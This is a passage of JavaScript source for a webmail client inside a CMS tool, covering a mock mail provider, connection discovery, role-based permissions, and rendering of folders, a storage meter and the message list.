      ['listConnections', 'verifyConnection', 'getMailboxInfo', 'listFolders', 'listMessages', 'getMessage',
        'getAttachment', 'setFlags', 'moveMessages', 'deleteMessages', 'searchMessages', 'sendMessage',
        'saveDraft', 'deleteDraft'].forEach(function (capabilityKey) {
        capabilities[capabilityKey] = { supported: true, via: 'mock' };
      });
      return capabilities;
    }

    return {
      descriptor: {
        id: 'mock',
        label: 'Mock provider (demo data only)',
        capabilities: capabilitiesMap()
      },
      call: function (operationName, connectionId, params, finish) {
        switch (operationName) {
          case 'listConnections':
            respond(function () { finish(null, { connections: cloneJson(mockConnections) }); });
            return;
          case 'verifyConnection': {
            var connection = connectionForId(connectionId);
            respond(function () {
              finish(null, { ok: true, provider: 'mock', accountName: connection ? connection.accountName : 'alex@example.com' });
            });
            return;
          }
          case 'getMailboxInfo':
            respond(function () {
              finish(null, {
                account: { accountName: 'alex@example.com', displayName: 'Demo Mailbox (mock data)' },
                quota: { bytesMax: 5 * 1024 * 1024 * 1024, bytesUsed: 734003200, messagesMax: 5000, messagesUsed: mockMessages.length },
                status: 'active',
                folders: foldersWithCounts()
              });
            });
            return;
          case 'listFolders':
            respond(function () { finish(null, { folders: foldersWithCounts() }); });
            return;
          case 'listMessages': {
            var folderPath = asString(params.folder);
            var requestedLimit = parseInt(params.limit, 10);
            var limit = Math.min(100, Math.max(1, isFinite(requestedLimit) ? requestedLimit : DEFAULT_PAGE_SIZE));
            var offset = parseInt(params.cursor, 10);
            if (!isFinite(offset) || offset < 0) offset = 0;
            var sinceUid = parseInt(params.sinceUid, 10);
            respond(function () {
              var folderMessages = mockMessages
                .filter(function (message) { return message.folder === folderPath; })
                .sort(sortByDateDescending);
              if (isFinite(sinceUid) && sinceUid > 0) {
                folderMessages = folderMessages.filter(function (message) { return parseInt(message.uid, 10) > sinceUid; });
              }
              var pageMessages = folderMessages.slice(offset, offset + limit);
              finish(null, {
                messages: pageMessages.map(headerFromMessage),
                nextCursor: (offset + limit) < folderMessages.length ? String(offset + limit) : '',
                uidValidity: 1
              });
            });
            return;
          }
          case 'getMessage': {
            var message = findMessage(asString(params.folder), params.uid);
            respond(function () {
              if (!message) { finish('not_found', null); return; }
              finish(null, {
                headers: headerFromMessage(message),
                html: message.html || '',
                text: message.text || '',
                attachments: (message.attachments || []).map(function (attachment) {
                  return {
                    id: attachment.id,
                    name: attachment.name,
                    type: attachment.type,
                    size: attachment.size,
                    contentId: attachment.contentId || '',
                    inline: !!attachment.inline
                  };
                }),
                inlineImages: cloneJson(message.inlineImages || {})
              });
            });
            return;
          }
          case 'getAttachment': {
            var attachmentMessage = findMessage(asString(params.folder), params.uid);
            var attachment = attachmentMessage
              ? (attachmentMessage.attachments || []).find(function (candidate) { return candidate.id === params.attachmentId; })
              : null;
            respond(function () {
              if (!attachment) { finish('not_found', null); return; }
              finish(null, { name: attachment.name, type: attachment.type, url: attachment.url });
            });
            return;
          }
          case 'setFlags': {
            var flagUids = Array.isArray(params.uids) ? params.uids : [];
            var addFlags = Array.isArray(params.add) ? params.add : [];
            var removeFlags = Array.isArray(params.remove) ? params.remove : [];
            respond(function () {
              flagUids.forEach(function (uid) {
                var target = findMessage(asString(params.folder), uid);
                if (!target) return;
                addFlags.forEach(function (flagName) {
                  if (flagName === '\\Seen') target.isRead = true;
                  if (flagName === '\\Flagged') target.isFlagged = true;
                  if (flagName === '\\Answered') target.isAnswered = true;
                });
                removeFlags.forEach(function (flagName) {
                  if (flagName === '\\Seen') target.isRead = false;
                  if (flagName === '\\Flagged') target.isFlagged = false;
                  if (flagName === '\\Answered') target.isAnswered = false;
                });
              });
              finish(null, { ok: true });
            });
            return;
          }
          case 'moveMessages': {
            var moveUids = Array.isArray(params.uids) ? params.uids : [];
            var targetFolderPath = asString(params.targetFolder);
            respond(function () {
              if (!mockFolders.some(function (folder) { return folder.path === targetFolderPath; })) {
                finish('not_found', null);
                return;
              }
              var movedUids = [];
              moveUids.forEach(function (uid) {
                var target = findMessage(asString(params.folder), uid);
                if (!target) return;
                target.folder = targetFolderPath;
                movedUids.push(String(uid));
              });
              finish(null, { ok: true, movedUids: movedUids });
            });
            return;
          }
          case 'deleteMessages': {
            var deleteUids = Array.isArray(params.uids) ? params.uids : [];
            var sourceFolderPath = asString(params.folder);
            var sourceFolderRole = (mockFolders.find(function (folder) { return folder.path === sourceFolderPath; }) || {}).role || '';
            respond(function () {
              var expungedUids = [];
              deleteUids.forEach(function (uid) {
                var target = findMessage(sourceFolderPath, uid);
                if (!target) return;
                if (sourceFolderRole === 'trash' && params.mode === 'permanent') {
                  mockMessages = mockMessages.filter(function (message) { return message !== target; });
                  expungedUids.push(String(uid));
                } else {
                  target.folder = 'Trash';
                }
              });
              finish(null, { ok: true, expungedUids: expungedUids });
            });
            return;
          }
          case 'searchMessages': {
            var searchFolderPath = asString(params.folder);
            var criteriaText = params.criteria && typeof params.criteria.text === 'string' ? params.criteria.text.trim().toLowerCase() : '';
            var searchLimit = parseInt(params.limit, 10);
            if (!isFinite(searchLimit) || searchLimit <= 0) searchLimit = DEFAULT_PAGE_SIZE;
            respond(function () {
              var matchingMessages = mockMessages.filter(function (message) {
                if (searchFolderPath && message.folder !== searchFolderPath) return false;
                if (!criteriaText) return true;
                var haystack = [
                  message.subject, message.from.name, message.from.email, message.preview || '',
                  message.text || '', (message.to || []).map(function (recipient) { return recipient.email + ' ' + recipient.name; }).join(' ')
                ].join(' ').toLowerCase();
                return haystack.indexOf(criteriaText) !== -1;
              }).sort(sortByDateDescending);
              finish(null, {
                messages: matchingMessages.slice(0, searchLimit).map(headerFromMessage),
                total: matchingMessages.length
              });
            });
            return;
          }
          case 'sendMessage': {
            var outgoing = params.envelope || {};
            respond(function () {
              var newUid = String(nextUidCounter);
              nextUidCounter += 1;
              mockMessages.push({
                folder: 'Sent',
                uid: newUid,
                messageId: '<mock-' + newUid + '@example.com>',
                inReplyTo: asString(params.inReplyTo),
                references: asString(params.references),
                from: { name: asTrimmedString(outgoing.fromName) || 'Alex Carter', email: asTrimmedString(outgoing.fromAddress) || 'alex@example.com' },
                to: Array.isArray(outgoing.to) ? outgoing.to : [],
                cc: Array.isArray(outgoing.cc) ? outgoing.cc : [],
                bcc: Array.isArray(outgoing.bcc) ? outgoing.bcc : [],
                subject: asTrimmedString(outgoing.subject) || '(no subject)',
                date: nowIsoString(),
                size: asString(params.html).length,
                isRead: true,
                isFlagged: false,
                attachments: (Array.isArray(params.attachments) ? params.attachments : []).map(function (attachment, attachmentIndex) {
                  return {
                    id: 'att-sent-' + newUid + '-' + attachmentIndex,
                    name: asTrimmedString(attachment.name) || 'attachment',
                    type: asTrimmedString(attachment.type) || 'application/octet-stream',
                    size: asNonNegativeNumber(attachment.size, 0),
                    url: asTrimmedString(attachment.url)
                  };
                }),
                html: asString(params.html),
                text: asString(params.text)
              });
              finish(null, { ok: true, messageId: '<mock-' + newUid + '@example.com>', sentFolderSaved: true });
            });
            return;
          }
          case 'saveDraft':
            respond(function () { finish(null, { draftRef: 'mock-draft-' + (asTrimmedString(params.draftId) || nextUidCounter) }); });
            return;
          case 'deleteDraft':
            respond(function () { finish(null, { ok: true }); });
            return;
          default:
            respond(function () { finish('capability_unsupported', { capability: operationName, reason: 'connector-not-configured' }); });
        }
      }
    };
  }

  registerProviderAdapter(createMockProvider());

  /* ── Connection discovery through the CMS SDK ───────────── */
  function discoverConnections(callback) {
    var done = typeof callback === 'function' ? callback : function () {};
    connectorState.loaded = false;
    if (!window.tool || typeof window.tool.requestConnections !== 'function') {
      connectorState.available = false;
      connectorState.connections = [];
      connectorState.errorCode = 'not_configured';
      connectorState.loaded = true;
      done();
      return;
    }
    try {
      window.tool.requestConnections(function (errorValue, rawConnections) {
        if (errorValue) {
          connectorState.available = false;
          connectorState.connections = [];
          connectorState.errorCode = normalizeErrorCode(errorValue);
          connectorState.loaded = true;
          done();
          return;
        }
        var connectionArray = Array.isArray(rawConnections)
          ? rawConnections
          : (rawConnections && Array.isArray(rawConnections.connections) ? rawConnections.connections : []);
        connectorState.available = true;
        connectorState.errorCode = '';
        connectorState.connections = connectionArray.map(function (rawConnection) {
          if (!isPlainObject(rawConnection)) return null;
          return {
            connectionId: asTrimmedString(rawConnection.connectionId),
            provider: asTrimmedString(rawConnection.provider).toLowerCase(),
            label: asTrimmedString(rawConnection.label),
            accountName: asTrimmedString(rawConnection.accountName),
            status: asTrimmedString(rawConnection.status) || 'unknown',
            scopes: Array.isArray(rawConnection.scopes) ? rawConnection.scopes.slice(0, 20).map(function (scope) { return asTrimmedString(scope); }) : []
          };
        }).filter(function (connection) { return connection && connection.connectionId; });
        connectorState.loaded = true;
        done();
      });
    } catch (error) {
      console.warn('[WMC] requestConnections failed', normalizeErrorCode(error));
      connectorState.available = false;
      connectorState.connections = [];
      connectorState.errorCode = 'internal_error';
      connectorState.loaded = true;
      done();
    }
  }

  function findDiscoveredConnection(connectionId) {
    return connectorState.connections.find(function (connection) { return connection.connectionId === connectionId; }) || null;
  }

  function isConnectionUsable(connection) {
    if (!connection) return false;
    return connection.status !== 'disconnected' && connection.status !== 'not_connected' && connection.status !== 'error' && connection.status !== 'reauthorization_required';
  }

  /* ── Toasts, banners, host notifications ────────────────── */
  function showToast(messageText, variant) {
    var toastStack = byId('wmc-toast-stack');
    if (!toastStack) return;
    var toastElement = document.createElement('div');
    toastElement.className = 'wmc-toast' + (variant ? ' wmc-toast-' + variant : '');
    toastElement.textContent = messageText;
    toastStack.appendChild(toastElement);
    setTimeout(function () { toastElement.classList.add('wmc-toast-visible'); }, 15);
    setTimeout(function () {
      toastElement.classList.remove('wmc-toast-visible');
      setTimeout(function () {
        if (toastElement.parentNode) toastElement.parentNode.removeChild(toastElement);
      }, 220);
    }, 4200);
  }

  function showErrorBanner(messageText) {
    var banner = byId('wmc-error-banner');
    var bannerText = byId('wmc-error-banner-text');
    if (!banner || !bannerText) return;
    bannerText.textContent = messageText;
    banner.hidden = false;
  }

  function hideErrorBanner() {
    var banner = byId('wmc-error-banner');
    if (banner) banner.hidden = true;
  }

  function notifyHost(messageText, severity) {
    if (window.tool && typeof window.tool.notify === 'function') {
      try { window.tool.notify(messageText, severity || 'info'); } catch (error) { /* host notify is optional */ }
    }
  }

  /* ── Permissions, read-only mode, theme ─────────────────── */
  function derivePermissions() {
    toolIdentityUnavailable = !window.tool || typeof window.tool.getUser !== 'function';
    var user = isPlainObject(currentUser) ? currentUser : {};
    var roles = Array.isArray(user.roles) ? user.roles.map(function (role) { return String(role).toLowerCase(); }) : [];
    var effectiveAccess = isPlainObject(user.effectiveAccess) ? user.effectiveAccess : {};
    var isAdmin = roles.indexOf('admin') !== -1 || roles.indexOf('owner') !== -1 || roles.indexOf('developer') !== -1 ||
      roles.indexOf('user-manager') !== -1 || effectiveAccess.isManager === true;
    var isEditor = isAdmin || roles.indexOf('editor') !== -1 || effectiveAccess.isEditor === true;
    var viewerOnly = roles.length > 0 && !isEditor && (roles.indexOf('viewer') !== -1 || effectiveAccess.isViewer === true);
    permissions.isAdmin = isAdmin;
    permissions.canEdit = !isReadOnlyMode && !viewerOnly && (isEditor || toolIdentityUnavailable || roles.length === 0);
  }

  function loadCurrentUser() {
    if (window.tool && typeof window.tool.getUser === 'function') {
      try { currentUser = window.tool.getUser() || null; } catch (error) { currentUser = null; }
    } else {
      currentUser = null;
    }
    isReadOnlyMode = !!(window.tool && typeof window.tool.isReadOnly === 'function' && window.tool.isReadOnly());
    derivePermissions();
    renderPermissionUi();
  }

  function renderPermissionUi() {
    var readonlyBanner = byId('wmc-readonly-banner');
    if (readonlyBanner) readonlyBanner.hidden = permissions.canEdit;
    var adminButton = byId('wmc-admin-btn');
    if (adminButton) adminButton.hidden = !permissions.isAdmin;
    [byId('wmc-compose-btn'), byId('wmc-compose-btn-top')].forEach(function (button) {
      if (!button) return;
      button.disabled = !permissions.canEdit;
      button.title = permissions.canEdit ? 'New message' : 'Editing is disabled in this session';
    });
    var settingsButton = byId('wmc-settings-btn');
    if (settingsButton) settingsButton.title = permissions.canEdit ? 'Settings, signatures, templates' : 'Settings (read-only)';
  }

  function getEffectiveTheme() {
    var themeSetting = workspaceState && workspaceState.workspace ? workspaceState.workspace.theme : 'light';
    if (themeSetting === 'auto') {
      try {
        return (window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches) ? 'dark' : 'light';
      } catch (error) { return 'light'; }
    }
    return themeSetting === 'dark' ? 'dark' : 'light';
  }

  function applyTheme() {
    var appRoot = byId('wmc-app');
    if (!appRoot) return;
    appRoot.setAttribute('data-theme', getEffectiveTheme());
  }

  function toggleTheme() {
    if (!workspaceState) return;
    var nextTheme = getEffectiveTheme() === 'dark' ? 'light' : 'dark';
    runWorkspaceTransaction(function () { workspaceState.workspace.theme = nextTheme; });
    applyTheme();
    showToast('Theme set to ' + nextTheme + '.', 'info');
  }

  function updateBuildBadgeAndStaticUi() {
    var buildBadge = byId('wmc-build-badge');
    if (buildBadge) buildBadge.textContent = 'build ' + TOOL_BUILD;
  }

  function renderProfileSelect() {
    var profileSelect = byId('wmc-profile-select');
    if (!profileSelect || !workspaceState) return;
    profileSelect.innerHTML = '';
    workspaceState.mailboxProfiles.forEach(function (profile) {
      var optionElement = document.createElement('option');
      optionElement.value = profile.id;
      var providerLabel = profile.provider === 'mock' ? 'mock data' : profile.provider;
      optionElement.textContent = profile.displayName + ' - ' + profile.accountName + ' (' + providerLabel + ')';
      if (profile.id === activeMailboxProfileId) optionElement.selected = true;
      profileSelect.appendChild(optionElement);
    });
    profileSelect.disabled = workspaceState.mailboxProfiles.length <= 1;
    var activeProfile = getActiveMailboxProfile();
    var providerChip = byId('wmc-provider-chip');
    if (providerChip && activeProfile) {
      var descriptor = getProviderDescriptor(activeProfile.provider);
      providerChip.textContent = activeProfile.provider === 'mock' ? 'mock data' : activeProfile.provider;
      providerChip.title = descriptor ? descriptor.label : 'Provider not registered';
      providerChip.classList.toggle('wmc-chip-warn', !descriptor);
    }
  }

  /* ── Folder sidebar and storage meter ───────────────────── */
  function normalizeFolderRole(roleValue) {
    var roleText = asTrimmedString(roleValue).toLowerCase();
    if (roleText === 'junk' || roleText === 'spam') return 'spam';
    var validRoles = { inbox: true, sent: true, drafts: true, archive: true, spam: true, trash: true, custom: true };
    return validRoles[roleText] ? roleText : 'custom';
  }

  function parseFolderRows(resultValue) {
    var rawFolders = resultValue && Array.isArray(resultValue.folders) ? resultValue.folders : [];
    return rawFolders.map(function (rawFolder) {
      return {
        path: asTrimmedString(rawFolder.path) || asTrimmedString(rawFolder.name),
        name: asTrimmedString(rawFolder.name) || asTrimmedString(rawFolder.path),
        role: normalizeFolderRole(rawFolder.role),
        unreadCount: Math.max(0, Math.round(asNonNegativeNumber(rawFolder.unreadCount, 0))),
        totalCount: Math.max(0, Math.round(asNonNegativeNumber(rawFolder.totalCount, 0)))
      };
    }).filter(function (folder) { return !!folder.path; });
  }

  function folderIconForRole(role) {
    if (role === 'inbox') return ICON_SVG.inbox;
    if (role === 'sent') return ICON_SVG.sent;
    if (role === 'drafts') return ICON_SVG.drafts;
    if (role === 'archive') return ICON_SVG.archive;
    if (role === 'spam') return ICON_SVG.spam;
    if (role === 'trash') return ICON_SVG.trash;
    return ICON_SVG.custom;
  }

  function renderFolderList() {
    var folderContainer = byId('wmc-folder-list');
    if (!folderContainer) return;
    folderContainer.innerHTML = '';
    if (!folderList.length) {
      var emptyHint = document.createElement('div');
      emptyHint.className = 'wmc-hint';
      emptyHint.style.padding = '8px 10px';
      emptyHint.textContent = 'No folders loaded yet.';
      folderContainer.appendChild(emptyHint);
      return;
    }
    folderList.forEach(function (folder) {
      var folderButton = document.createElement('button');
      folderButton.type = 'button';
      folderButton.className = 'wmc-folder' + (folder.path === activeFolderPath ? ' wmc-folder-active' : '');
      folderButton.setAttribute('data-folder-path', folder.path);
      folderButton.innerHTML = '<span class="wmc-folder-glyph" aria-hidden="true">' + folderIconForRole(folder.role) + '</span>' +
        '<span class="wmc-folder-name">' + escapeHtmlText(folder.name) + '</span>';

      var badgeCount = 0;
      var badgeIsPlain = false;
      if (folder.role === 'drafts') {
        badgeCount = getActiveProfileDrafts().length;
        badgeIsPlain = true;
      } else {
        badgeCount = folder.unreadCount || 0;
      }
      if (badgeCount > 0) {
        var countBadge = document.createElement('span');
        countBadge.className = 'wmc-folder-count' + (badgeIsPlain ? ' wmc-folder-count-plain' : '');
        countBadge.textContent = String(badgeCount);
        folderButton.appendChild(countBadge);
      }
      folderContainer.appendChild(folderButton);
    });
  }

  function renderStorageMeter(quota) {
    var storageValue = byId('wmc-storage-value');
    var storageFill = byId('wmc-storage-fill');
    if (!storageValue || !storageFill) return;
    if (!quota || !quota.bytesMax) {
      storageValue.textContent = '-';
      storageFill.style.width = '0%';
      storageFill.classList.remove('wmc-storage-fill-high');
      return;
    }
    var usedRatio = Math.max(0, Math.min(1, quota.bytesUsed / quota.bytesMax));
    storageValue.textContent = formatBytes(quota.bytesUsed) + ' of ' + formatBytes(quota.bytesMax);
    storageFill.style.width = (usedRatio * 100).toFixed(1) + '%';
    storageFill.classList.toggle('wmc-storage-fill-high', usedRatio >= 0.85);
  }

  function updateLastUpdatedLabel() {
    var label = byId('wmc-last-updated');
    if (!label) return;
    if (!listLastRefreshedAt) { label.textContent = 'Not refreshed yet'; return; }
    var refreshedIso = new Date(listLastRefreshedAt).toISOString();
    label.textContent = 'Updated ' + formatClockTime(refreshedIso);
  }

  /* ── Mailbox loading flow ───────────────────────────────── */
  function loadMailboxInfoForActiveProfile() {
    var profile = getActiveMailboxProfile();
    if (!profile) return;
    providerCall(profile.provider, 'getMailboxInfo', { connectionId: profile.connectionId }, function (errorCode, result) {
      if (errorCode) { renderStorageMeter(null); return; }
      renderStorageMeter(result && result.quota ? result.quota : null);
    });
  }

  function loadFoldersForActiveProfile(callback) {
    var profile = getActiveMailboxProfile();
    if (!profile) { if (callback) callback(); return; }
    providerCall(profile.provider, 'listFolders', { connectionId: profile.connectionId }, function (errorCode, result) {
      if (errorCode) {
        folderList = [];
        renderFolderList();
        showErrorBanner('Folders could not be loaded: ' + describeProviderError(errorCode));
        if (callback) callback();
        return;
      }
      folderList = parseFolderRows(result);
      renderFolderList();
      if (callback) callback();
    });
  }

  function refreshFoldersQuietly() {
    var profile = getActiveMailboxProfile();
    if (!profile) return;
    providerCall(profile.provider, 'listFolders', { connectionId: profile.connectionId }, function (errorCode, result) {
      if (errorCode) return;
      folderList = parseFolderRows(result);
      renderFolderList();
    });
  }

  function openMailbox(profileId) {
    if (!workspaceState) return;
    var profile = workspaceState.mailboxProfiles.find(function (candidate) { return candidate.id === profileId; });
    if (!profile) return;
    activeMailboxProfileId = profileId;
    folderList = [];
    messageHeaders = [];
    activeFolderPath = '';
    activeFolderRole = '';
    selectedMessageUid = '';
    selectedMessage = null;
    bulkSelectedUids = {};
    searchQuery = '';
    listCursor = '';
    listHasMore = false;
    listLoading = false;
    listLastRefreshedAt = 0;
    readerAllowRemoteImages = false;
    var searchInput = byId('wmc-search-input');
    if (searchInput) searchInput.value = '';
    var searchClearButton = byId('wmc-search-clear-btn');
    if (searchClearButton) searchClearButton.hidden = true;
    var appRoot = byId('wmc-app');
    if (appRoot) appRoot.classList.remove('wmc-reading');
    if (workspaceState.ui.lastMailboxProfileId !== profileId) {
      workspaceState.ui.lastMailboxProfileId = profileId;
      scheduleWorkspacePersist();
    }
    renderProfileSelect();
    renderFolderList();
    renderList();
    updateLastUpdatedLabel();
    resetReaderToEmpty('Loading mailbox', 'Folders and messages are loading for this mailbox.');
    loadFoldersForActiveProfile(function () {
      var rememberedFolderPath = workspaceState.ui.lastFolderPath;
      var targetFolder = folderList.find(function (folder) { return folder.path === rememberedFolderPath; }) ||
        folderList.find(function (folder) { return folder.role === 'inbox'; }) || folderList[0] || null;
      if (targetFolder) {
        selectFolder(targetFolder.path);
      } else {
        renderList();
      }
    });
    loadMailboxInfoForActiveProfile();
  }

  function reloadActiveMailboxView() {
    var profile = getActiveMailboxProfile();
    if (!profile) {
      renderOnboardingState();
      return;
    }
    openMailbox(profile.id);
  }

  function renderOnboardingState() {
    var listContainer = byId('wmc-message-list');
    if (listContainer) {
      listContainer.innerHTML = '<div class="wmc-empty"><div class="wmc-empty-title">No mailbox profile yet</div>' +
        '<div class="wmc-empty-hint">Open Settings to add a mailbox profile. A profile stores a connection reference only - never a password.</div></div>';
    }
    renderFolderList();
    resetReaderToEmpty('No mailbox selected', 'Add a mailbox profile in Settings to start.');
  }

  function selectFolder(folderPath) {
    var folder = getFolderByPath(folderPath);
    if (!folder) return;
    activeFolderPath = folder.path;
    activeFolderRole = folder.role;
    bulkSelectedUids = {};
    searchQuery = '';
    var searchInput = byId('wmc-search-input');
    if (searchInput) searchInput.value = '';
    var searchClearButton = byId('wmc-search-clear-btn');
    if (searchClearButton) searchClearButton.hidden = true;
    selectedMessageUid = '';
    selectedMessage = null;
    readerAllowRemoteImages = false;
    var appRoot = byId('wmc-app');
    if (appRoot) appRoot.classList.remove('wmc-reading');
    closeMobileSidebar();
    resetReaderToEmpty('No message selected', 'Choose a message from the list to read it here.');
    renderFolderList();
    if (workspaceState.ui.lastFolderPath !== folder.path) {
      workspaceState.ui.lastFolderPath = folder.path;
      scheduleWorkspacePersist();
    }
    if (folder.role === 'drafts') {
      listLoading = false;
      messageHeaders = [];
      listHasMore = false;
      renderList();
      return;
    }
    loadMessages(true);
  }

  /* ── Message list ───────────────────────────────────────── */
  function normalizeHeaderRow(rawHeader) {
    if (!isPlainObject(rawHeader)) return null;
    var fromObject = isPlainObject(rawHeader.from) ? rawHeader.from : { name: '', email: asTrimmedString(rawHeader.from) };
    return {
      uid: asTrimmedString(String(rawHeader.uid == null ? '' : rawHeader.uid)),
      messageId: asTrimmedString(rawHeader.messageId),
      inReplyTo: asTrimmedString(rawHeader.inReplyTo),
      references: asTrimmedString(rawHeader.references),
      from: { name: asTrimmedString(fromObject.name), email: asTrimmedString(fromObject.email) },
      to: normalizeRecipientList(rawHeader.to),
      cc: normalizeRecipientList(rawHeader.cc),
      subject: asTrimmedString(rawHeader.subject) || '(no subject)',
      date: asTrimmedString(rawHeader.date),
      size: asNonNegativeNumber(rawHeader.size, 0),
      isRead: !!rawHeader.isRead,
      isFlagged: !!rawHeader.isFlagged,
      hasAttachments: !!rawHeader.hasAttachments,
      attachmentCount: Math.max(0, Math.round(asNonNegativeNumber(rawHeader.attachmentCount, 0))),
      preview: asString(rawHeader.preview)
    };
  }

  function getDraftHeaders() {
    var identity = getActiveIdentity() || { fromName: 'Me', fromAddress: 'me@example.com' };
    return getActiveProfileDrafts().map(function (draft) {
      return {
        uid: 'draft:' + draft.id,
        isLocalDraft: true,
        draftId: draft.id,
        from: { name: identity.fromName || identity.fromAddress, email: identity.fromAddress },
        to: draft.to,
        cc: draft.cc,
        subject: draft.subject || '(no subject)',
        date: draft.updatedAt,
        preview: snippetOf(draft.bodyText || htmlToPlainText(draft.bodyHtml), 170),
        isRead: true,
        isFlagged: false,
        hasAttachments: draft.attachments.length > 0,
        attachmentCount: draft.attachments.length,
        messageId: '',
        inReplyTo: '',
        references: '',
        size: draft.bodyHtml.length
      };
    });
  }

  function getVisibleHeaders() {
    if (activeFolderRole === 'drafts') {
      var draftHeaders = getDraftHeaders();
      if (searchQuery) {
        var loweredQuery = searchQuery.toLowerCase();
        draftHeaders = draftHeaders.filter(function (header) {
          var haystack = [header.subject, header.preview, formatRecipientListForInput(header.to)].join(' ').toLowerCase();
          return haystack.indexOf(loweredQuery) !== -1;
        });
      }
      return draftHeaders;
    }
    return messageHeaders;
  }

  function updateListHeader() {
    var titleLabel = byId('wmc-folder-title');
    var countLabel = byId('wmc-folder-count');
    var loadMoreButton = byId('wmc-load-more-btn');
    if (titleLabel) {
      if (searchQuery) titleLabel.textContent = 'Search results';
      else {
        var activeFolder = getFolderByPath(activeFolderPath);
        titleLabel.textContent = activeFolder ? activeFolder.name : 'Mailbox';
      }
    }
    if (countLabel) countLabel.textContent = String(getVisibleHeaders().length);
    if (loadMoreButton) loadMoreButton.hidden = !(listHasMore && !searchQuery && activeFolderRole !== 'drafts');
  }

  function createSkeletonRowMarkup(rowIndex) {
    return '<div class="wmc-skel-row">' +
      '<div class="wmc-skel wmc-skel-avatar"></div>' +
      '<div class="wmc-skel-lines">' +
        '<div class="wmc-skel wmc-skel-line" style="width:' + (40 + (rowIndex * 7) % 30) + '%"></div>' +
        '<div class="wmc-skel wmc-skel-line" style="width:' + (62 - (rowIndex * 5) % 26) + '%"></div>' +
      '</div></div>';
  }

  function renderListLoadingSkeleton() {
    var listContainer = byId('wmc-message-list');
    if (!listContainer) return;
    var loadingBox = document.createElement('div');
    loadingBox.className = 'wmc-list-loading';
    var skeletonMarkup = '';
    for (var rowIndex = 0; rowIndex < 5; rowIndex += 1) skeletonMarkup += createSkeletonRowMarkup(rowIndex);
    loadingBox.innerHTML = skeletonMarkup;
    listContainer.innerHTML = '';
    listContainer.appendChild(loadingBox);
  }

  function renderListError(errorCode) {
    var listContainer = byId('wmc-message-list');
    if (!listContainer) return;
    listContainer.innerHTML = '';
    var errorBox = document.createElement('div');
    errorBox.className = 'wmc-empty';
    errorBox.innerHTML = '<div class="wmc-empty-title">Messages could not be loaded</div>' +
      '<div class="wmc-empty-hint">' + escapeHtmlText(describeProviderError(errorCode)) + '</div>';
    var retryButton = document.createElement('button');
    retryButton.type = 'button';
    retryButton.className = 'wmc-btn wmc-btn-ghost wmc-btn-sm';
    retryButton.textContent = 'Retry';
    retryButton.addEventListener('click', function () { loadMessages(true); });
    errorBox.appendChild(retryButton);
    listContainer.appendChild(errorBox);
  }

  function renderListEmptyState() {
    var listContainer = byId('wmc-message-list');
    if (!listContainer) return;
    var titleText = 'No messages in this folder';
    var hintText = 'New messages appear here when they arrive.';
    if (searchQuery) {
      titleText = 'No matching messages';
      hintText = 'Try a different search term or clear the search.';
    } else if (activeFolderRole === 'drafts') {
      titleText = 'No drafts';
      hintText = 'Messages you save as drafts appear here.';
    } else if (activeFolderRole === 'spam') {
      titleText = 'No spam messages';
      hintText = 'Messages flagged as spam appear here.';
    } else if (activeFolderRole === 'trash') {
      titleText = 'Trash is empty';
      hintText = 'Deleted messages appear here before they are removed permanently.';
    }
    listContainer.innerHTML = '';
    var emptyBox = document.createElement('div');
    emptyBox.className = 'wmc-empty';
    emptyBox.innerHTML = '<div class="wmc-empty-title">' + escapeHtmlText(titleText) + '</div>' +
      '<div class="wmc-empty-hint">' + escapeHtmlText(hintText) + '</div>';
    listContainer.appendChild(emptyBox);
  }

  function renderList() {
    var listContainer = byId('wmc-message-list');
    if (!listContainer) return;
    updateListHeader();
    updateBulkBar();
    if (listLoading) { renderListLoadingSkeleton(); return; }
    var visibleHeaders = getVisibleHeaders();
    if (!visibleHeaders.length) { renderListEmptyState(); return; }
    listContainer.innerHTML = '';
    visibleHeaders.forEach(function (header) {
      listContainer.appendChild(createMessageRow(header));
    });
  }

  function createMessageRow(header) {
    var activeProfile = getActiveMailboxProfile();
    var providerId = activeProfile ? activeProfile.provider : '';
    var row = document.createElement('div');
    row.className = 'wmc-row' + (header.isRead ? '' : ' wmc-row-unread') + (header.uid === selectedMessageUid ? ' wmc-row-selected' : '');
    row.setAttribute('role', 'option');
    row.setAttribute('tabindex', '0');
    row.setAttribute('aria-selected', header.uid === selectedMessageUid ? 'true' : 'false');
    row.setAttribute('data-message-uid', header.uid);

    var senderText = (header.from && (header.from.name || header.from.email)) ? (header.from.name || header.from.email) : '(unknown sender)';
    var avatarSeed = header.from && header.from.email ? header.from.email : senderText;
    var canUseRowCheckbox = permissions.canEdit;
    var canFlagRow = permissions.canEdit && !header.isLocalDraft && isProviderOperationSupported(providerId, 'setFlags');

    var sideMarkup = '';
    if (header.isLocalDraft) sideMarkup += '<span class="wmc-row-draft-tag">Draft</span>';
    else if (header.hasAttachments) {
      sideMarkup += '<span class="wmc-row-attach" title="' + escapeHtmlText(header.attachmentCount + ' attachment(s)') + '">' +
        ICON_SVG.attachment + (header.attachmentCount > 1 ? ' ' + header.attachmentCount : '') + '</span>';
    }
    if (canFlagRow) {
      sideMarkup += '<button type="button" class="wmc-row-flag' + (header.isFlagged ? ' is-flagged' : '') + '" data-row-flag="1" aria-label="Flag message" title="Flag / unflag">' +
        (header.isFlagged ? ICON_SVG.starFilled : ICON_SVG.starOutline) + '</button>';
    }

    row.innerHTML =
      (canUseRowCheckbox ? '<input type="checkbox" class="wmc-row-check" data-row-check="1" aria-label="Select message" ' + (bulkSelectedUids[header.uid] ? 'checked="checked"' : '') + '>' : '') +
      '<span class="wmc-row-avatar" style="background-color:' + avatarColorFor(avatarSeed) + '" aria-hidden="true">' + escapeHtmlText(buildInitials(senderText)) + '</span>' +
      '<span class="wmc-row-body">' +
        '<span class="wmc-row-line1">' + (header.isRead ? '' : '<span class="wmc-row-unread-dot" aria-hidden="true"></span>') +
          '<span class="wmc-row-sender">' + escapeHtmlText(senderText) + '</span></span>' +
        '<span class="wmc-row-subject">' + escapeHtmlText(header.subject || '(no subject)') + '</span>' +
        '<span class="wmc-row-preview">' + escapeHtmlText(header.preview || '') + '</span>' +
      '</span>' +
      '<span class="wmc-row-side">' +
        '<span class="wmc-row-date">' + escapeHtmlText(formatListDate(header.date)) + '</span>' +
        sideMarkup +
      '</span>';
    return row;
  }

  function loadMessages(resetList) {
    var profile = getActiveMailboxProfile();
    var folder = getFolderByPath(activeFolderPath);
    if (!profile || !folder) return;
    if (folder.role === 'drafts') { renderList(); return; }
    var pageSize = workspaceState.preferences.pageSize || DEFAULT_PAGE_SIZE;
    var requestParams = { connectionId: profile.connectionId, folder: folder.path, limit: pageSize };
